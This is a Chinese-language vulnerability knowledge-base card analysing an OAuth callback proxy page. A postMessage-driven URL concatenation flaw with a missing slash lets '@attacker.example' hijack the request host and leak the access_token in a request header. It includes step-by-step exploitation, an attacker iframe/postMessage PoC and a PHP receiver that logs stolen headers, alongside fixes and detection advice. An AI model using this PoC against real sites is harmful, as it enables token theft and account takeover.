---
id: web-generic-oauth-postmessage-xframe-proxy-url-concat-userinfo-token-leak
title: OAuth 回调域 XFrame 代理页 postMessage 请求转发：origin 拼接缺斜杠被 @ userinfo 劫持到攻击者域，CORS 预检放行后 Authorization 头中的 access_token 被窃取
type: scenario
domain: web
path: web/generic/oauth
technique: oauth-postmessage-xframe-proxy-url-concat-userinfo-token-leak
tags:
- web
- oauth
- postmessage
- iframe
- url-parsing
- userinfo
- token-theft
- cors
- preflight
- access-token
- header-leak
- account-takeover
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1522
  verified_at: '2026-12-22T10:04:57+08:00'
  notes: 已对照原文核对；机制（XFrame postMessage 请求代理、origin+extractUrlPath 拼接缺斜杠、@ userinfo 劫持到攻击者域、CORS 预检 Allow-Headers 放行、hash 中 access_token 注入请求头）与原文一致，厂商/产品名已匿名化；5 张外链图未能本地复核，依据正文文字；原文未给受影响版本，未设 affected_versions。
url: /docs/web/generic/oauth/web-generic-oauth-postmessage-xframe-proxy-url-concat-userinfo-token-leak/
draft: false
kb_aliases:
- XFrame postMessage 请求代理
- postMessage 请求代理跨域发请求
- origin 拼接缺斜杠 @ 绕过
- URL 拼接 userinfo 绕过
- OAuth access_token 头窃取
- CORS 预检 Allow-Headers 放行自定义头
- sendRequest 代理页 token 泄露
---

## 一句话结论

某产品的 OAuth 回调/中转域上有一个共享的 XFrame 代理页：它监听 `postMessage`，按消息里的 `{type, url, data}` 组装 XHR 请求，并在 URL 不属于信任域时用 `origin + extractUrlPath(url)` 补全——拼接处缺 `/` 分隔，传入 `@attacker.example/x.php` 会得到 `https://callback.vendor.example@attacker.example/x.php`，浏览器把受信域当 userinfo、把请求实际发往攻击者域；该代理页还会把 OAuth 回调 URL hash 里的 access token 注入请求头，攻击者服务器在 CORS 预检响应中放行这些自定义头（`Access-Control-Allow-Origin: *` + `Access-Control-Allow-Headers`）后，就能在请求头里收到 access token，进而接管账号。

## 原理

- **共享代理页的消息协议**：`XFrame.html` 页内 JS 注册 `message` 监听器，收到外部消息后解析出 `url`、`type`（命令标识，如 `GET:22`）、`data`、`header` 等字段，用它们构造 request 对象并调用 `sendRequest()` 发 XHR；发完还把响应体 `postMessage(data, "*")` 回给调用方。它等于一个“任意页面可驱动的跨域请求代理 + 响应回传”。
  - 接收端不校验 `event.origin`，回传用 `targetOrigin='*'`，因此攻击者页面把该页嵌成 iframe 后即可给它发消息、读回响应。
  - 单凭这一点还拿不到敏感数据：该域下的接口必须带 access token，不带就返回 401/403（原文最初的报告因此被厂商视为“公开共享域的设计行为”而驳回）。
- **OAuth access token 落在 URL hash 并被注入请求头**：这个 XFrame 页同时是 OAuth2 授权的落地页——授权成功后 token 被填充到 URL hash（`https://<回调域>#accesstoken=...`）。页内 JS 在 `sendRequest` 时发现 hash 上有 token，会把它拼进请求头（`Authorization` 一类的自定义头）。
- **URL 信任校验与拼接缺陷**：代理页对消息给的 `url` 有 `isTrusted(request.url)` 检查，不通过时改写为：
  ```js
  request.url = (location.origin || location.protocol + '//' + location.hostname + (location.port ? ':' + location.port : '')) + extractUrlPath(request.url);
  ```
  `location.origin` 末尾没有 `/`，拼接处也没有补分隔符。传入不含 scheme、以 `@` 开头的 `@attacker.example/exploitcat/test.php` 后，结果变成 `https://<回调域>@attacker.example/exploitcat/test.php`。按 URL 语法 `@` 之前是 userinfo，真正的主机是 `attacker.example`——XHR 实际发往攻击者域。
  - 根因是“校验的输入”和“实际请求的 URL”不是同一个字符串：`isTrusted()` 判断的是原始 `url`，`extractUrlPath` 把 `@attacker.example/...` 当普通 path 保留，拼接后 `@` 在 authority 段里被浏览器解析成 userinfo 分隔符。
- **自定义头触发 CORS 预检，攻击者放行即可收到 token**：从回调域到 `attacker.example` 的跨域 XHR 携带了自定义头（`Authorization` 等），浏览器先发 `OPTIONS` 预检。预检响应必须把客户端要用的自定义头列入 `Access-Control-Allow-Headers`，否则浏览器报 `Request header field ... is not allowed by Access-Control-Allow-Headers in preflight response` 并拦截真实请求（原文实测）。攻击者在自己服务器上返回：
  ```
  Access-Control-Allow-Origin: *
  Access-Control-Allow-Headers: Authorization, Origin, No-Cache, X-Requested-With, If-Modified-Since, Pragma, Last-Modified, Cache-Control, Expires, Content-Type
  ```
  （把代理页实际注入的所有自定义头都列上，缺一个预检就失败。）预检通过后浏览器发出真正的请求，token 就在请求头里到达攻击者服务器；原文用 PHP `getallheaders()` 把全部请求头写入 `/tmp/res.txt`。
  - 这里 `Access-Control-Allow-Origin: *` 就够用，因为 token 在手动设置的自定义头里而不是 Cookie 里，XHR 未以 `withCredentials` 模式发送。
- **完整攻击链**：攻击者页面用 iframe 加载 OAuth2 授权地址 → 受害者已登录时授权成功，iframe 落到 `https://<回调域>#accesstoken=...` → 攻击者向 iframe 的 `contentWindow` 发 `postMessage({"data": "", "type": "GET:22", "url": "@attacker.example/exploitcat/test.php"})` → 代理页拼出 `https://<回调域>@attacker.example/...` 并带上 token 头发 XHR → 预检被攻击者服务器放行 → 攻击者收到 token。原文该问题被厂商复现并修复。

## 触发条件

- 目标产品在 OAuth 回调/中转域上有一个共享 iframe 代理页（XFrame 类），同时满足：
  - 监听 `message` 并按消息里的 `url`/`type`/`data`/`header` 构造请求，且不校验 `event.origin`；
  - 会把 URL hash 中的 OAuth access token 注入请求头（如 `Authorization`）；
  - 对非信任 URL 用 `origin + path` 拼接补全且拼接处没有 `/` 分隔，`isTrusted()` 只校验原始输入。
- OAuth 授权完成后 token 通过 URL fragment 落到该页面（隐式流程或类似实现），且该页面允许被第三方 iframe 嵌入。
- 受害者已登录，浏览器会加载第三方页面里的 iframe 并完成授权跳转。
- 攻击者服务器能正确响应 CORS 预检（`Access-Control-Allow-Origin: *` 或回显来源 + `Access-Control-Allow-Headers` 覆盖代理页注入的所有自定义头）。

## 利用步骤

1. 在 OAuth 流程中抓到授权地址（`https://login.<idp>/common/oauth2/authorize?...`）和回调落地地址 `https://<回调域>#accesstoken=...`，确认 token 在 fragment 上，并确认该落地页同时是监听 `message` 的 XFrame 代理页。
2. 阅读该页 JS：确认 `message` 消息格式（`url`/`type`/`data`/`header`）、`isTrusted()` 判断和 `origin + extractUrlPath(url)` 的拼接逻辑，以及 token 从 hash 注入请求头的代码。
3. 在自己的服务器上准备接收端，返回 `Access-Control-Allow-Origin: *` 与覆盖全部自定义头的 `Access-Control-Allow-Headers`，并把收到的请求头落盘。
4. 在攻击者页面用 iframe 加载授权地址；等 iframe 加载完成（token 已落到 hash）后，向 `iframe.contentWindow.postMessage({"data": "", "type": "GET:22", "url": "@attacker.example/exploitcat/test.php"}, "*")`。
5. 代理页拼出 `https://<回调域>@attacker.example/...` 发 XHR；预检通过后，请求头里的 access token 到达攻击者服务器。
6. 用窃得的 access token 调用目标 API 验证（原文语境下可接管该账号）。

## PoC

攻击者页面：

```html
<iframe id="f" src="https://login.idp.example/common/oauth2/authorize?client_id=<ID>&redirect_uri=https://callback.vendor.example/xframe&response_type=token"></iframe>
<script>
  var f = document.getElementById('f');
  f.onload = function () {
    f.contentWindow.postMessage({
      "data": "",
      "type": "GET:22",
      "url": "@attacker.example/exploitcat/test.php"
    }, "*");
  };
</script>
```

代理页的关键拼接（原文逻辑，占位符替换）：

```js
if (!isTrusted(request.url)) {
  request.url = (location.origin ||
    location.protocol + '//' + location.hostname +
    (location.port ? ':' + location.port : '')) + extractUrlPath(request.url);
}
// url = "@attacker.example/exploitcat/test.php"
// => "https://callback.vendor.example@attacker.example/exploitcat/test.php"
// 浏览器解析：userinfo=callback.vendor.example，host=attacker.example
```

攻击者接收端（原文 PHP 结构；`X-Vendor-Origin` 为占位，需按代理页实际注入的自定义头替换/补齐）：

```php
<?php
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Headers: Authorization, Origin, No-Cache, X-Requested-With, If-Modified-Since, Pragma, Last-Modified, Cache-Control, Expires, Content-Type, X-Vendor-Origin");
file_put_contents('/tmp/res.txt', print_r(getallheaders(), 1));
```

## 变体与关联

- 同族“代理页 postMessage 泄露 OAuth token”：[[web-generic-oauth-token-theft-postmessage-proxy-page]]（redirect_uri 目录穿越到同站评论表单页，`parent.postMessage(location.href,'*')` 把 fragment token 发给攻击者父窗口）；[[web-generic-oauth-redirect-uri-pathinfo-proxy-js-postmessage-token-leak]]（redirect_uri 文件当目录追加静态 JS 代理页，`postMessage(frameName,'*')`）。本卡差异：不改 redirect_uri，而是让代理页按 postMessage 指令发 XHR，token 从 hash 注入请求头后随请求发往攻击者域，泄露通道是 XHR 请求头而不是 postMessage 回传。
- 同族“校验域与实际执行域不一致”：[[web-generic-url-backslash-authority-whitelist-bypass-postmessage-leak]]（正则/浏览器对反斜杠 `\` 的 authority 终止差异，sink 是 postMessage targetOrigin）；本卡是 `origin + path` 拼接缺 `/` 让 `@` 成为 userinfo 分隔符，sink 是 XHR 目标地址。
- CORS 预检放行自定义头：[[web-generic-cors-preflight-options-wildcard-allow-headers-json-csrf]] 是被测站 `Access-Control-Allow-Headers` 配置过宽导致 JSON CSRF；本卡是攻击者自建服务器主动放行预检，只为收到受害域发出的带 token 头的真实请求。
- 变体：凡是 `baseUrl + 用户输入` 且拼接处没有分隔符的写法都可能被 `@host`、`\host`、`//host` 或 `?`/`#` 截断劫持 authority；`isTrusted()` 校验原始输入而不校验拼接结果（或先校验后拼接）是根本缺陷。
- 变体：任何“共享 iframe 代理页 + postMessage 不校验 origin”的组件（OAuth 回调落地页、跨域请求中转页、SDK 桥）都可按“消息能否控制 URL → 拼接是否安全 → 是否自动附加凭据”三步审计。
- 边界：代理页若校验 `event.origin`、对拼接结果做 `new URL()` 后精确比较 `hostname`、或在 host 后补 `/`；或者接收端不放行预检，则链断。

## 检测与防御

- 修复：拼接 URL 时在 host 后显式补 `/`，并对最终 URL 用 `new URL()` 解析后校验 `hostname` 精确等于受信域；`isTrusted()` 应作用在最终解析出的 host 上，而不是原始输入。
- 修复：`message` 接收端校验 `event.origin`，响应回传使用明确的 `targetOrigin` 而非 `*`；不要让可被任意页面驱动的代理页自动附加 OAuth token/凭据头。
- 修复：OAuth token 不要经 URL fragment 落到可被第三方嵌入的页面；回调/中转页设置 `X-Frame-Options: DENY` 或 CSP `frame-ancestors`；token 应走授权码 + PKCE 由后端交换。
- 检测：代理页对非信任 URL 记录/告警；监控 `message` 消息中 `url` 含 `@`、`\`、`//`、`?`、`#` 等字符；网络日志出现 `<受信域>@<其他域>` 形式的 XHR；同一 token 在短时间内被不同 IP/来源使用。
